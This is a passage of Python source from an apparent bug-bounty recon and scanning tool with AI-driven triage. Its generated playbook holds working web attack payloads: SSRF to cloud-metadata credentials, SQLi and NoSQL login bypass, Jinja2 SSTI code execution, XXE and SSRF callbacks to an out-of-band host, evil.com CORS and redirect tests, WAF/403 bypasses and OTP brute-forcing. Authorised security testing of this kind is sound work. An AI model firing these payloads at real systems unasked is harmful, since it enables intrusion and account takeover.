    base = (f"Title: {title}\nURL: {f.get('url') or f.get('host','')}\n"
            f"Severity(reported): {f.get('severity','?')}\nCategory: {f.get('category','?')}\n"
            f"Evidence: {(f.get('evidence') or f.get('snippet') or f.get('detail',''))[:400]}")

    p1 = ai_parse_json(ai_ask(
        f"""## PHASE 1 — INITIAL REVIEW\n{base}\n
Decide if this is worth validating. Is the evidence specific? Real vuln or false positive? Realistic impact?
Return JSON: {{"decision":"PROCEED|REJECT","reasoning":"2-3 sentences","risk":"what an attacker gains","validation_plan":"how to confirm"}}""",
        provider, model, AI_TRIAGE_SYSTEM))

    out = {"title": title, "url": f.get("url") or f.get("host",""),
           "category": f.get("category",""), "reported_severity": f.get("severity","?"),
           "decision": p1.get("decision","?"), "reasoning": p1.get("reasoning","")}

    if str(p1.get("decision","")).upper() == "REJECT":
        out["decision"] = "REJECTED"
        return out

    p3 = ai_parse_json(ai_ask(
        f"""## PHASE 2+3 — VALIDATION & SEVERITY\n{base}\nValidation plan: {p1.get('validation_plan','')}\n
Write copy-paste reproduction and assess final severity using CVSS 3.1.
Return JSON: {{"reproduced":true|false,"confidence":0-100,"repro_steps":["..."],"commands":["curl ..."],
"severity":"Critical|High|Medium|Low","cvss_score":0.0-10.0,"cvss_vector":"AV:.../...",
"report_title":"...","summary":"2-3 sentences","business_impact":"...","remediation":"...","bounty_estimate":"$X-$Y"}}""",
        provider, model, AI_TRIAGE_SYSTEM))

    try: conf = int(str(p3.get("confidence",0)).replace("%",""))
    except Exception: conf = 0
    out["decision"] = "CONFIRMED" if (p3.get("reproduced") or conf >= 40) else "LIKELY_FP"
    out["confidence"] = conf
    out["final_severity"] = p3.get("severity", f.get("severity","?"))
    try: out["cvss"] = float(str(p3.get("cvss_score",0)).split()[0])
    except Exception: out["cvss"] = 0.0
    for k in ("cvss_vector","report_title","summary","business_impact","remediation","bounty_estimate"):
        out[k] = p3.get(k,"")
    out["repro_steps"] = p3.get("repro_steps",[]) or []
    out["commands"] = p3.get("commands",[]) or []
    return out

def run_ai_triage(findings: list, provider: str, model: str, min_sev: str = "Medium") -> list:
    order = {"Critical":0,"High":1,"Medium":2,"Low":3,"Info":4}
    cutoff = order.get(min_sev, 2)
    queue = [f for f in findings if order.get(f.get("severity","Info"),4) <= cutoff]
    results = []
    ui.phase("AI Triage")   # own the status label so it isn't the stale "Verification…"
    for i, f in enumerate(queue, 1):
        console.print(f"  [{i}/{len(queue)}] triaging: {(f.get('title') or 'finding')[:60]}"
                      if not HAS_RICH else f"  [dim][{i}/{len(queue)}][/dim] {(f.get('title') or 'finding')[:60]}")
        results.append(ai_triage_finding(f, provider, model))
    return results

def ai_attack_plan(domain: str, findings: list, provider: str, model: str) -> str:
    top = sorted(findings, key=lambda x: SEV_ORDER.get(x.get("severity","Info"),4))[:25]
    summary = "\n".join(f"- [{f.get('severity')}] {f.get('title') or f.get('detail','')} ({f.get('url','')})" for f in top)
    return ai_ask(
        f"""Target: {domain}\nRecon findings (top {len(top)}):\n{summary}\n
Produce a prioritised attack plan: top 3 chains to pursue first (with concrete steps + tools),
what to look for in responses, and low/medium/high effort per chain. Under 450 words.""",
        provider, model, "You are a senior penetration tester. Be practical and specific.")


def build_ai_analysis_context(result: "ScanResult", max_endpoints: int = 60,
                              max_params: int = 60, max_findings: int = 40) -> dict:
    """Compact, serialisable snapshot of the WHOLE scan for the deep-analysis AI.

    Pure (no I/O) so it can be unit-tested. Caps list sizes to keep the prompt
    within token budgets.
    """
    tech = {}
    for host, items in (result.technologies or {}).items():
        tech[host] = items[:8] if isinstance(items, list) else items
    findings = [{"severity": f.get("severity"),
                 "title": f.get("title") or f.get("detail") or f.get("header"),
                 "url": f.get("url") or f.get("host")}
                for f in (result.findings or [])][:max_findings]
    return {
        "target": result.target,
        "subdomains": (result.subdomains or [])[:40],
        "live_hosts": [h.get("url") if isinstance(h, dict) else h
                       for h in (result.live_hosts or [])][:40],
        "technologies": tech,
        "waf": result.waf_detected or {},
        "endpoints": (result.endpoints or [])[:max_endpoints],
        "parameters": (result.parameters or [])[:max_params],
        "findings": findings,
        "finding_counts": result.summary or {},
    }


AI_ANALYSIS_SYSTEM = (
    "You are a senior web application penetration tester reviewing the output of an "
    "AUTOMATED, deterministic recon scanner. The scanner only runs fixed checks and "
    "WILL have missed things. Your job is to reason about what a human should look at "
    "next — gaps, untested surfaces and plausible chains — WITHOUT inventing findings. "
    "This is an UNAUTHENTICATED black-box scan. Be concrete and tie every point to the "
    "actual hosts/tech/endpoints shown. Mark anything unproven as 'needs manual check'."
)


def ai_deep_analysis(result: "ScanResult", provider: str, model: str) -> str:
    """Feed the AI the full scan context; get a gap-analysis + final report (markdown)."""
    ctx = build_ai_analysis_context(result)
    prompt = (
        "Here is the full scan context as JSON:\n\n```json\n"
        + json.dumps(ctx, indent=2, ensure_ascii=False)
        + "\n```\n\nWrite a markdown analyst report with these sections:\n"
        "1. **Coverage gaps** — vuln classes / surfaces the automated scan did NOT test "
        "or that need manual review, specific to the tech and endpoints above.\n"
        "2. **Deeper leads** — for each interesting host/endpoint, the concrete manual "
        "tests to run next (name the tool/command).\n"
        "3. **Plausible chains** — how the observed items might combine.\n"
        "4. **Prioritised next actions** — an ordered checklist (most promising first).\n"
        "5. **Analyst verdict** — one short paragraph: what is worth time vs. a dead end.\n"
        "Do not claim vulnerabilities that aren't evidenced. Under 700 words."
    )
    return ai_ask(prompt, provider, model, AI_ANALYSIS_SYSTEM, max_tokens=3000)


# ── Main ──────────────────────────────────────────────────────────────────────
# ══════════════════════════════════════════════════════════════════════════════
#  v5.0 — EXTERNAL TOOL AUDIT + MANUAL-METHODS PLAYBOOK + RED-TEAM MATRIX
# ══════════════════════════════════════════════════════════════════════════════

# (name, category, install hint, target-wired one-liner template)
EXTERNAL_TOOLS = [
    ("subfinder",    "recon",     "go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest",
     "subfinder -d {domain} -all -recursive -silent | tee subs.txt"),
    ("amass",        "recon",     "go install github.com/owasp-amass/amass/v4/...@master",
     "amass enum -passive -d {domain} | tee amass.txt   # (v5 dropped -o; stdout+tee instead)"),
    ("dnsx",         "recon",     "go install github.com/projectdiscovery/dnsx/cmd/dnsx@latest",
     "cat subs.txt | dnsx -silent -a -resp -o resolved.txt"),
    ("naabu",        "recon",     "go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest",
     "naabu -list resolved.txt -top-ports 1000 -silent -o ports.txt"),
    ("httpx",        "recon",     "go install github.com/projectdiscovery/httpx/cmd/httpx@latest",
     "cat subs.txt | httpx -silent -title -tech-detect -status-code -o live.txt"),
    ("katana",       "crawl",     "go install github.com/projectdiscovery/katana/cmd/katana@latest",
     "katana -u https://{domain} -jc -kf all -d 5 -silent -o crawl.txt"),
    ("gau",          "crawl",     "go install github.com/lc/gau/v2/cmd/gau@latest",
     "gau {domain} --subs | tee gau.txt"),
    ("waybackurls",  "crawl",     "go install github.com/tomnomnom/waybackurls@latest",
     "waybackurls {domain} | tee wayback.txt"),
    ("gf",           "triage",    "go install github.com/tomnomnom/gf@latest  (+ copy gf patterns to ~/.gf)",
     "cat gau.txt wayback.txt | gf xss | tee xss_params.txt   # also: ssrf sqli idor redirect lfi ssti"),
    ("ffuf",         "content",   "go install github.com/ffuf/ffuf/v2@latest",
     "ffuf -w ~/wordlists/common.txt -u https://{domain}/FUZZ -mc all -fc 404 -ac -o ffuf.json"),
    ("feroxbuster",  "content",   "brew install feroxbuster",
     "feroxbuster -u https://{domain} -w ~/wordlists/common.txt -x php,json,bak -C 404"),
    ("arjun",        "params",    "pipx install arjun",
     "arjun -u https://{domain}/api/ -m GET,POST -oT arjun.txt"),
    ("paramspider",  "params",    "pipx install paramspider",
     "paramspider -d {domain}"),
    ("x8",           "params",    "cargo install x8",
     "x8 -u 'https://{domain}/' -w ~/wordlists/params.txt   # brute-force hidden params"),
    ("uro",          "triage",    "pipx install uro",
     "cat gau.txt wayback.txt | uro | tee urls.txt   # collapse near-dup URLs"),
    ("qsreplace",    "triage",    "go install github.com/tomnomnom/qsreplace@latest",
     "cat urls.txt | qsreplace FUZZ   # swap every param value for injection"),
    ("gospider",     "crawl",     "go install github.com/jaeles-project/gospider@latest",
     "gospider -s https://{domain} -d 3 -c 10 --js --sitemap --robots -q"),
    ("hakrawler",    "crawl",     "go install github.com/hakluke/hakrawler@latest",
     "echo https://{domain} | hakrawler -d 3 -subs -u"),
    ("nuclei",       "scan",      "go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest",
     "nuclei -u https://{domain} -severity low,medium,high,critical -o nuclei.txt"),
    ("dalfox",       "xss",       "go install github.com/hahwul/dalfox/v2@latest",
     "cat xss_params.txt | dalfox pipe --skip-bav --waf-evasion -o dalfox.txt"),
    ("sqlmap",       "sqli",      "pipx install sqlmap  (or apt/brew)",
     "sqlmap -u 'https://{domain}/?id=1' --batch --risk 3 --level 5 --random-agent --tamper=space2comment"),
    ("ghauri",       "sqli",      "pipx install ghauri",
     "ghauri -u 'https://{domain}/?id=1' --batch --dbs"),
    ("commix",       "cmdi",      "pipx install commix  (or git clone commixproject/commix)",
     "commix -u 'https://{domain}/?q=1' --batch --level 2   # command injection"),
    ("crlfuzz",      "crlf",      "go install github.com/dwisiswant0/crlfuzz/cmd/crlfuzz@latest",
     "echo https://{domain} | crlfuzz -s   # CRLF / header injection"),
    ("kxss",         "xss",       "go install github.com/Emoe/kxss@latest",
     "cat urls.txt | kxss   # which params reflect unfiltered XSS chars"),
    ("interactsh-client", "oob",  "go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest",
     "interactsh-client -v    # use the generated OOB domain in blind SQLi/SSRF/XXE/RCE"),
    ("trufflehog",   "secrets",   "brew install trufflehog",
     "trufflehog github --org={org} --only-verified"),
    ("wscat",        "websocket", "npm i -g wscat",
     'wscat -c "wss://{domain}/ws" -H "Origin: https://evil.com"   # CSWSH origin test'),
]


def check_external_tools(domain: str, org: str = "") -> list:
    """Report which offensive CLIs are installed + target-wired one-liners."""
    import shutil
    rows = []
    for name, cat, install, oneliner in EXTERNAL_TOOLS:
        path = shutil.which(name)
        try:
            cmd = oneliner.format(domain=domain, org=org or domain.split(".")[0])
        except Exception:
            cmd = oneliner
        rows.append({"tool": name, "category": cat, "installed": bool(path),
                     "path": path or "", "install": install, "oneliner": cmd})
    return rows


def print_tool_audit(rows: list):
    present = [r for r in rows if r["installed"]]
    missing = [r for r in rows if not r["installed"]]
    ui._clear_status()
    if HAS_RICH:
        RAW.print(f"\n[bold]External tool audit[/bold] — "
                  f"[green]{len(present)} installed[/green], [yellow]{len(missing)} missing[/yellow]")
        for r in present:
            RAW.print(f"  [green]✓[/green] {r['tool']:<16} [dim]{r['category']}[/dim]")
        for r in missing:
            RAW.print(f"  [yellow]✗[/yellow] {r['tool']:<16} [dim]{r['install']}[/dim]")
    else:
        RAW.print(f"\nExternal tools: {len(present)} installed, {len(missing)} missing")
        for r in present: RAW.print(f"  ✓ {r['tool']} ({r['category']})")
        for r in missing: RAW.print(f"  ✗ {r['tool']} — install: {r['install']}")


def print_tool_summary(rows: list):
    """One-line tool status at startup (the full per-tool list is only shown with
    an explicit --tools). Names the missing ones + how to auto-install."""
    present = [r for r in rows if r["installed"]]
    missing = [r for r in rows if not r["installed"]]
    ui._clear_status()
    n, total = len(present), len(rows)
    if not missing:
        RAW.print(f"[green]🧰 Tools {n}/{total} ready[/green]" if HAS_RICH
                  else f"Tools {n}/{total} ready")
        return
    names = ", ".join(r["tool"] for r in missing[:8]) + ("…" if len(missing) > 8 else "")
    if HAS_RICH:
        RAW.print(f"[yellow]🧰 Tools {n}/{total} ready[/yellow] [dim]— missing: {names}[/dim]  "
                  f"[dim](run [bold]--install-missing[/bold] to auto-install, or --tools for the full list)[/dim]")
    else:
        RAW.print(f"Tools {n}/{total} ready — missing: {names} (run --install-missing, or --tools for details)")


def _go_bin_dir() -> str:
    """Resolve Go's bin dir ($GOPATH/bin, else ~/go/bin)."""
    try:
        r = subprocess.run(["go", "env", "GOPATH"], capture_output=True, text=True, timeout=10)
        gp = (r.stdout or "").strip()
        if gp:
            return os.path.join(gp.split(os.pathsep)[0], "bin")
    except Exception:
        pass
    return os.path.expanduser("~/go/bin")


def ensure_go_bin_on_path() -> str:
    """Prepend Go's bin dir to this process's PATH so freshly `go install`-ed
    tools (and ones the user already has in ~/go/bin but never added to PATH) are
    found immediately — fixes the usual 'tool shows missing but is installed'."""
    d = _go_bin_dir()
    cur = os.environ.get("PATH", "")
    if os.path.isdir(d) and d not in cur.split(os.pathsep):
        os.environ["PATH"] = cur + os.pathsep + d
    return d


def _install_gf_patterns():
    """gf is useless without its pattern files — fetch the standard + bug-bounty sets."""
    try:
        gfdir = os.path.expanduser("~/.gf")
        os.makedirs(gfdir, exist_ok=True)
        tmp = tempfile.mkdtemp(prefix="gfpat_")
        for repo, sub in (("https://github.com/tomnomnom/gf", "examples"),
                          ("https://github.com/1ndianl33t/Gf-Patterns", "")):
            dst = os.path.join(tmp, re.sub(r"\W+", "_", repo))
            subprocess.run(["git", "clone", "--depth", "1", repo, dst],
                           capture_output=True, timeout=90)
            srcdir = os.path.join(dst, sub) if sub else dst
            for fn in os.listdir(srcdir) if os.path.isdir(srcdir) else []:
                if fn.endswith(".json"):
                    shutil.copy(os.path.join(srcdir, fn), gfdir)
        shutil.rmtree(tmp, ignore_errors=True)
    except Exception:
        pass


def install_missing_tools(rows: list, per_tool_timeout: int = 600) -> list:
    """Auto-install the external CLIs that are missing, using each tool's recorded
    install command. Trusted commands (from EXTERNAL_TOOLS, not user input).
    Updates `rows` in place with the new install state."""
    ensure_go_bin_on_path()
    missing = [r for r in rows if not r["installed"]]
    ui._clear_status()
    if not missing:
        RAW.print("[green]✓ All external tools already installed.[/green]" if HAS_RICH
                  else "✓ All external tools already installed.")
        return rows
    RAW.print(f"\n[bold]⬇ Auto-installing {len(missing)} missing tool(s)…[/bold]" if HAS_RICH
              else f"\n⬇ Auto-installing {len(missing)} missing tool(s)…")
    for r in missing:
        name = r["tool"]
        cmd = r["install"].split("(")[0].strip()        # drop parenthetical notes
        mgr = cmd.split()[0] if cmd else ""
        # map pipx→pip --user when pipx is absent
        if mgr == "pipx" and shutil.which("pipx") is None:
            cmd = cmd.replace("pipx install", f"{sys.executable} -m pip install --user")
            mgr = sys.executable
        need = mgr if os.sep not in mgr else os.path.basename(mgr)
        if shutil.which(need) is None and not os.path.exists(mgr):
            RAW.print(f"  [yellow]✗ {name}[/yellow] — '{need}' not available; install it first "
                      f"([dim]{r['install']}[/dim])" if HAS_RICH
                      else f"  ✗ {name} — '{need}' not available; install it first: {r['install']}")
            continue
        ui.progress(f"installing {name} …")
        RAW.print(f"  [dim]… {name}: {cmd}[/dim]" if HAS_RICH else f"  … {name}: {cmd}")
        try:
            p = subprocess.run(cmd, shell=True, capture_output=True, text=True,
                               timeout=per_tool_timeout)
            ok = (p.returncode == 0)
            err = (p.stderr or p.stdout or "").strip().splitlines()[-1:] if not ok else []
        except subprocess.TimeoutExpired:
            ok, err = False, ["timed out"]
        except Exception as e:
            ok, err = False, [e.__class__.__name__]
        if ok and name == "gf":
            _install_gf_patterns()
        ensure_go_bin_on_path()
        now = bool(shutil.which(name))
        r["installed"], r["path"] = now, (shutil.which(name) or "")
        if now:
            RAW.print(f"  [green]✓ {name} installed[/green]" if HAS_RICH else f"  ✓ {name} installed")
        else:
            tail = (" — " + err[0]) if err else ""
            RAW.print(f"  [yellow]✗ {name} failed{tail}[/yellow] — run manually: [dim]{r['install']}[/dim]"
                      if HAS_RICH else f"  ✗ {name} failed{tail} — run manually: {r['install']}")
    ok_n = sum(1 for r in rows if r["installed"])
    RAW.print(f"[bold]Tools now installed: {ok_n}/{len(rows)}[/bold]\n" if HAS_RICH
              else f"Tools now installed: {ok_n}/{len(rows)}\n")
    return rows


# Red-team chaining matrix: a lone finding that is "nothing" becomes reportable
# only when chained. Keep standalone noise OUT of reports; build the chain first.
REDTEAM_CHAINS = [
    ("Open redirect",         "+ OAuth code theft via redirect_uri",         "ATO (Critical)"),
    ("Subdomain takeover",    "+ OAuth redirect_uri registered on it",       "ATO (Critical)"),
    ("SSRF (DNS-only)",       "+ internal svc access + data retrieval (IMDS)","Creds/RCE (Crit)"),
    ("Host header injection", "+ password-reset email uses the host",        "ATO (High)"),
    ("CORS wildcard+creds",   "+ credentialed request exfils user data",     "High"),
    ("CSRF",                  "+ sensitive action (email/funds change)",     "High"),
    ("Rate-limit bypass",     "+ OTP/token brute succeeds",                  "ATO (High)"),
    ("403/ACL bypass",        "+ admin function reached behind it",          "High/Critical"),
    ("Self-XSS",              "+ CSRF/login-CSRF to trigger on victim",      "Medium"),
    ("GraphQL introspection", "+ auth-bypass mutation or IDOR on node()",    "High"),
    ("S3 listing",            "+ JS bundle API keys / OAuth secrets",        "High"),
]


def _manual_md(result: "ScanResult", domain: str, base_url: str, scan_urls: list,
               tool_rows: list) -> str:
    """Build the per-target MANUAL testing playbook (markdown)."""
    params = (result.parameters or [])[:25]
    sample_p = params[0] if params else "id"
    eps = (result.endpoints or [])[:15]
    forbidden = [f["url"] for f in result.findings
                 if f.get("category") == "access-bypass"][:10]
    waf_lines = []
    for host, w in (result.waf_detected or {}).items():
        if w.get("vendor"):
            waf_lines.append(f"- **{host}** → {w['vendor']} ({w.get('confidence')})")
            for t in w.get("bypass_tips", [])[:6]:
                waf_lines.append(f"    - {t}")
    waf_block = "\n".join(waf_lines) or "- No WAF fingerprinted (or --waf not run)."

    present = [r["tool"] for r in tool_rows if r["installed"]]
    pipe = "\n".join(f"{r['oneliner']}" for r in tool_rows
                     if r["category"] in ("recon", "crawl", "triage", "content"))

    ep_list = "\n".join(f"- `{e}`" for e in eps) or "- (run with --wayback --param-mine --js to populate)"
    param_list = ", ".join(f"`{p}`" for p in params) or "(none mined yet)"
    chain_rows = "\n".join(f"| {a} | {b} | {c} |" for a, b, c in REDTEAM_CHAINS)

    return f"""# Manual Testing Playbook — {domain}

> Generated by bounty_recon.py v{VERSION}. **Authorised targets only.**
> The scanner automates the obvious; THIS file is the by-hand checklist for the
> leads it can only point at. Proxy everything through Burp/Caddy and confirm by
> hand before reporting. Marker discipline: use a unique random string (not a
> generic word) so reflection is unambiguous:
> ```bash
> m=$(head -c 12 /dev/urandom | base64 | tr -d '+/=' | head -c 12)
> curl -s "{base_url}/search?q=$m" | grep -c "$m"   # reflection iff > 0
> ```

Base URL: `{base_url}`  |  Live hosts: {len(result.live_hosts or [])}  |  Mined params: {len(result.parameters or [])}

---

## 0. Recon → content → triage pipeline (installed: {', '.join(present) or 'none — see --tools'})
```bash
# ── setup (run once per shell) ──────────────────────────────────────────────
export PATH="$PATH:$HOME/go/bin"                 # so go-installed tools are found
WL=~/wordlists/common.txt                        # content-discovery wordlist
[ -f "$WL" ] || {{ mkdir -p ~/wordlists && curl -sSL \\
  https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt \\
  -o "$WL"; }}
# ────────────────────────────────────────────────────────────────────────────
{pipe}
```

## 1. WAF / 403 bypass — the "403→302" hunt (manual)
Detected WAF:
{waf_block}

When a path/endpoint returns **403/401**, a mutated request that returns **302/301/307/405/500** means a *different, often less-protected code path* was reached. Walk the matrix in order — stop at the first status/body change, then confirm in Burp:

```bash
U="{forbidden[0] if forbidden else base_url + '/admin'}"
# 1) path normalisation (edge-vs-origin parser differential)
for p in '/%2e/' '/.' '//' '/;/' '/..;/' '%2f' '/%252e/' '..%2f' ; do
  curl -sk -o /dev/null -w "$p -> %{{http_code}}\\n" "$U$p"; done
# 2) trailing chars
for s in '/' '//' '/.' '?' '#' '%20' '%09' '.json' ; do
  curl -sk -o /dev/null -w "$s -> %{{http_code}}\\n" "$U$s"; done
# 3) trusted-proxy headers (single + combos)
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Original-URL: /' 'X-Rewrite-URL: /' \\
         'True-Client-IP: 127.0.0.1' 'X-Forwarded-Host: localhost' \\
         'Forwarded: for=127.0.0.1;host=localhost;proto=http' ; do
  curl -sk -o /dev/null -w "[$h] -> %{{http_code}}\\n" -H "$h" "$U"; done
# 4) method tampering (ACL often guards GET only)
for m in POST PUT PATCH DELETE OPTIONS TRACE FOO ; do
  curl -sk -o /dev/null -w "$m -> %{{http_code}}\\n" -X "$m" "$U"; done
# 5) ffuf the whole matrix at once
ffuf -w bypass-headers.txt:H -u "$U" -mc all   # -H "FUZZ"
```
WAF-evasion payload order (arsenal): **encoding → parser-quirk → protocol → vendor rule**. Most wins land at parser-quirk because the WAF and origin disagree on what a valid request is.

## 2. Discovered endpoints to test by hand
{ep_list}

Mined parameters: {param_list}

## 3. Per-class manual recipes (sample param `{sample_p}`)

### IDOR / BOLA  (highest $ / effort)
```bash
# numeric / UUID swap between two of YOUR OWN test accounts (A, B)
curl -sk "{base_url}/api/user/1001/profile" -H "Authorization: Bearer $A"   # your id
curl -sk "{base_url}/api/user/1002/profile" -H "Authorization: Bearer $A"   # victim id → leak?
# method swap, old api version, add param
curl -sk -X PUT "{base_url}/api/user/1002" -H "Authorization: Bearer $A"
curl -sk "{base_url}/v1/users/1002"   # vs protected /v2/
curl -sk "{base_url}/api/orders?user_id=1002" -H "Authorization: Bearer $A"
```

### SSRF  (param `url`,`next`,`dest`,`image`,`callback`,`webhook`)
```bash
OOB=yourid.oast.pro   # interactsh / Collaborator
curl -sk "{base_url}/fetch?url=http://$OOB/"                 # confirm egress
curl -sk "{base_url}/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# allow-list bypass: http://127.1  http://2130706433  http://[::1]  http://evil.com@127.0.0.1
# gopher → redis/memcached: gopher://127.0.0.1:6379/_  ; redirect chain if filter only checks 1st URL
```

### XSS  (reflected/stored/DOM)
```bash
# reflect test with marker, then escalate context
curl -sk "{base_url}/?{sample_p}=xss${{RANDOM}}svg/onload=alert(1)"
# polyglot (HTML/JS/attr):
'">><marquee><img src=x onerror=confirm(1)></marquee>
# DOM sinks: location.hash/search/name → innerHTML/eval/document.write  (grep the JS)
# automate the reflected set: cat xss_params.txt | dalfox pipe --waf-evasion
```

### SQLi / NoSQLi
```bash
# error+boolean+time, MySQL/PG/MSSQL
curl -sk "{base_url}/?{sample_p}=1'"         ; curl -sk "{base_url}/?{sample_p}=1' AND SLEEP(5)-- -"
sqlmap -u "{base_url}/?{sample_p}=1" --batch --level 5 --risk 3 --random-agent --tamper=space2comment,between
# NoSQL auth bypass (JSON body):
curl -sk -X POST "{base_url}/api/login" -H 'Content-Type: application/json' \\
  -d '{{"username":{{"$ne":null}},"password":{{"$ne":null}}}}'
```

### SSTI
```bash
# send each; a 49 / 7777777 in the response = engine hit
for p in '{{{{7*7}}}}' '${{7*7}}' '<%= 7*7 %>' '#{{7*7}}' '{{{{7*"7"}}}}' ; do
  curl -sk "{base_url}/?{sample_p}=$p"; echo; done
# Jinja2 RCE: {{{{config.__class__.__init__.__globals__['os'].popen('id').read()}}}}
```

### XXE / file-upload / open-redirect / CORS / JWT / GraphQL
```bash
# XXE: POST an XML body with <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://$OOB/">]> — OOB confirms
# Upload: swap Content-Type, double ext (x.php.jpg), magic bytes, SVG with <image href=file:///etc/passwd>
# Open redirect: {base_url}/login?next=//evil.com  (then chain to OAuth redirect_uri for ATO)
# CORS:  curl -sk -H "Origin: https://evil.com" -I "{base_url}/api/me"  → look for ACAO reflect + ACAC:true
# JWT:   alg:none, HS/RS key confusion, kid path traversal; hashcat -m 16500 jwt rockyou.txt
# GraphQL: POST {{"query":"{{__schema{{types{{name fields{{name}}}}}}}}"}} → map mutations → IDOR on node()
```

### Auth / MFA / rate-limit (your own test accounts)
```bash
# OTP brute (no rate limit): ffuf -w <(seq -w 000000 999999) -u {base_url}/api/verify-otp -X POST \\
#   -H 'Content-Type: application/json' -d '{{"otp":"FUZZ"}}' -fc 400,429 -t 5
# MFA workflow skip: after user+pass, go straight to /dashboard skipping /mfa/verify
# password-reset: host-header injection → token in attacker-controlled link; token reuse/no-expiry
```

---

## 4. Red-team chaining matrix (don't report the left column alone — build the chain)
| Standalone (≈ nothing) | Chain with | Result |
|---|---|---|
{chain_rows}

## 5. OOB-or-it-didn't-happen
Every **blind** primitive (SQLi/SSRF/XXE/RCE/XSS) needs an out-of-band callback
(interactsh / Burp Collaborator) before you believe it. A SQL-error string in a
500 page is not proof — a callback is.

## 6. Never submit alone (kills your validity ratio)
Missing security headers · missing SPF/DKIM/DMARC · GraphQL introspection alone ·
version banners w/o working CVE · clickjacking on non-sensitive pages · CORS `*`
w/o creds exfil · logout/login CSRF · self-XSS · open-redirect w/o ATO chain ·
rate-limit on non-critical forms · internal IP in error · weak ciphers · missing
cookie flags alone.
"""


def _residual_manual_md(result: "ScanResult", domain: str, base_url: str) -> str:
    """The SHORT by-hand appendix for the single report: only the checks the
    scanner cannot safely automate itself — they need YOUR authenticated test
    accounts (writes, MFA/session logic, cross-account proof). Everything else in
    the old playbook is now executed automatically by the scan."""
    eps = [e for e in (result.endpoints or []) if "/api/" in e][:12]
    ep_list = "\n".join(f"- `{e}`" for e in eps) or "- (none discovered)"
    return f"""---

## 🔑 Remaining by-hand checks (need YOUR test accounts) — {domain}

> The scan already auto-tested missing-authz, broken-auth (forged token), 401/403
> bypass, BOLA/ID-enumeration, SSRF, SSTI, SQLi and the OOB command-injection
> battery. These last items need two real accounts / a write you must authorise,
> so they stay manual by design (the scanner never fires blind writes).

**Mass-assignment (write):** for each writable object, add a privileged field and re-read:
```bash
curl -s -X PATCH '{base_url}/api/<object>' -H 'Authorization: <you>' \\
  -H 'Content-Type: application/json' -d '{{"role":"admin","is_admin":true}}'   # then GET it back
```
**Cross-account IDOR/BOLA proof:** re-run the scan with `--auth-a` and `--auth-b`
(two of your accounts) to auto-diff; or by hand swap account-B's object id into an
account-A request and confirm A sees B's data.

**Auth / MFA / rate-limit (your own accounts):**
- MFA skip — after user+pass, request `/dashboard` directly, skipping `/mfa/verify`.
- OTP / token brute — `ffuf -w <(seq -w 000000 999999) -u {base_url}/api/verify-otp -X POST -d '{{"otp":"FUZZ"}}' -fc 400,429 -t 5`
- Password-reset — host-header injection into the reset link; token reuse / no-expiry.

**API endpoints worth manual review:**
{ep_list}

*Never submit alone: missing headers, SPF/DKIM/DMARC, GraphQL introspection, version
banners w/o a working CVE, clickjacking on non-sensitive pages, CORS `*` w/o creds,
self-XSS, open-redirect w/o an ATO chain.*
"""


def generate_manual_playbook(result: "ScanResult", domain: str, base_url: str,
                             scan_urls: list, tool_rows: list, out_path: Path):
    out_path.write_text(_manual_md(result, domain, base_url, scan_urls, tool_rows),
                        encoding="utf-8")


# ══════════════════════════════════════════════════════════════════════════════
#  INTERACTIVE MENU — run the script with no args (or --menu) for a guided TUI.
#  Presets at the top, "EVERYTHING" at the bottom, plus a custom module picker.
# ══════════════════════════════════════════════════════════════════════════════
_MENU_PRESETS = [
    # key, icon, title, blurb, builder(host)->extra argv (host added by caller)
    ("1", "🛰", "Passive recon",  "read-only OSINT — no probes sent",                 ["--profile", "passive"]),
    ("2", "🛡", "Safe scan",      "default modules, no active injection",             ["--profile", "safe"]),
    ("3", "💥", "Aggressive",     "all modules + active injection",                   ["--profile", "aggressive"]),
    ("4", "🔥", "EVERYTHING",     "redteam · confirmed-only · AI · OOB · 1 report",   ["__EVERYTHING__"]),
]

def _ask(prompt, default=""):
    try:
        suffix = f" [dim]({default})[/dim]" if (default and HAS_RICH) else (f" ({default})" if default else "")
        RAW.print(f"[bold cyan]?[/bold cyan] {prompt}{suffix}" if HAS_RICH else f"? {prompt}{suffix}")
        v = input("  > ").strip()
        return v or default
    except (EOFError, KeyboardInterrupt):
        return default

def _ask_yn(prompt, default=False):
    d = "Y/n" if default else "y/N"
    v = _ask(f"{prompt} [{d}]", "").lower()
    if not v:
        return default
    return v[0] == "y"

def _menu_banner():
    if HAS_RICH:
        RAW.print(Panel(f"[bold cyan]{_BANNER_ART}[/bold cyan]\n"
                        f"[dim]v{VERSION}[/dim]  [bold]recon · scan · AI-triage[/bold]  "
                        f"[dim]— authorised targets only[/dim]",
                        border_style="cyan", padding=(1, 3), title="[bold]bounty_recon[/bold]",
                        subtitle="[dim]interactive mode[/dim]"))
    else:
        RAW.print(_BANNER_ART)
        RAW.print(f"v{VERSION}  recon · scan · AI-triage — authorised targets only\n")

def _menu_table():
    if HAS_RICH:
        t = RichTable(show_header=True, header_style="bold magenta", border_style="dim",
                      title="[bold]Choose what to run[/bold]", title_justify="left", expand=False)
        t.add_column("#", style="bold cyan", justify="center", width=3)
        t.add_column("", width=2)
        t.add_column("Preset", style="bold", no_wrap=True)
        t.add_column("What it does", style="dim")
        for key, icon, title, blurb, _ in _MENU_PRESETS:
            style = "bold red" if key == "4" else ""
            t.add_row(key, icon, f"[{style}]{title}[/{style}]" if style else title, blurb)
        t.add_row("5", "🎛", "Custom…", "pick individual modules yourself")
        t.add_row("6", "🔎", "Tools audit", "check which external tools are installed")
        t.add_row("0", "🚪", "Quit", "")
        RAW.print(t)
    else:
        for key, icon, title, blurb, _ in _MENU_PRESETS:
            RAW.print(f"  {key}) {title:14s} — {blurb}")
        RAW.print("  5) Custom…   6) Tools audit   0) Quit")

# module key → (flag, label) for the custom picker
_MENU_MODULES = [
    ("nuclei", "Nuclei templates"), ("js", "JS secrets/endpoints"), ("s3", "Cloud buckets"),
    ("graphql", "GraphQL audit"), ("waf", "WAF fingerprint"), ("ssrf", "SSRF"),
    ("xss", "Reflected XSS"), ("ssti", "SSTI"), ("open_redirect", "Open redirect"),
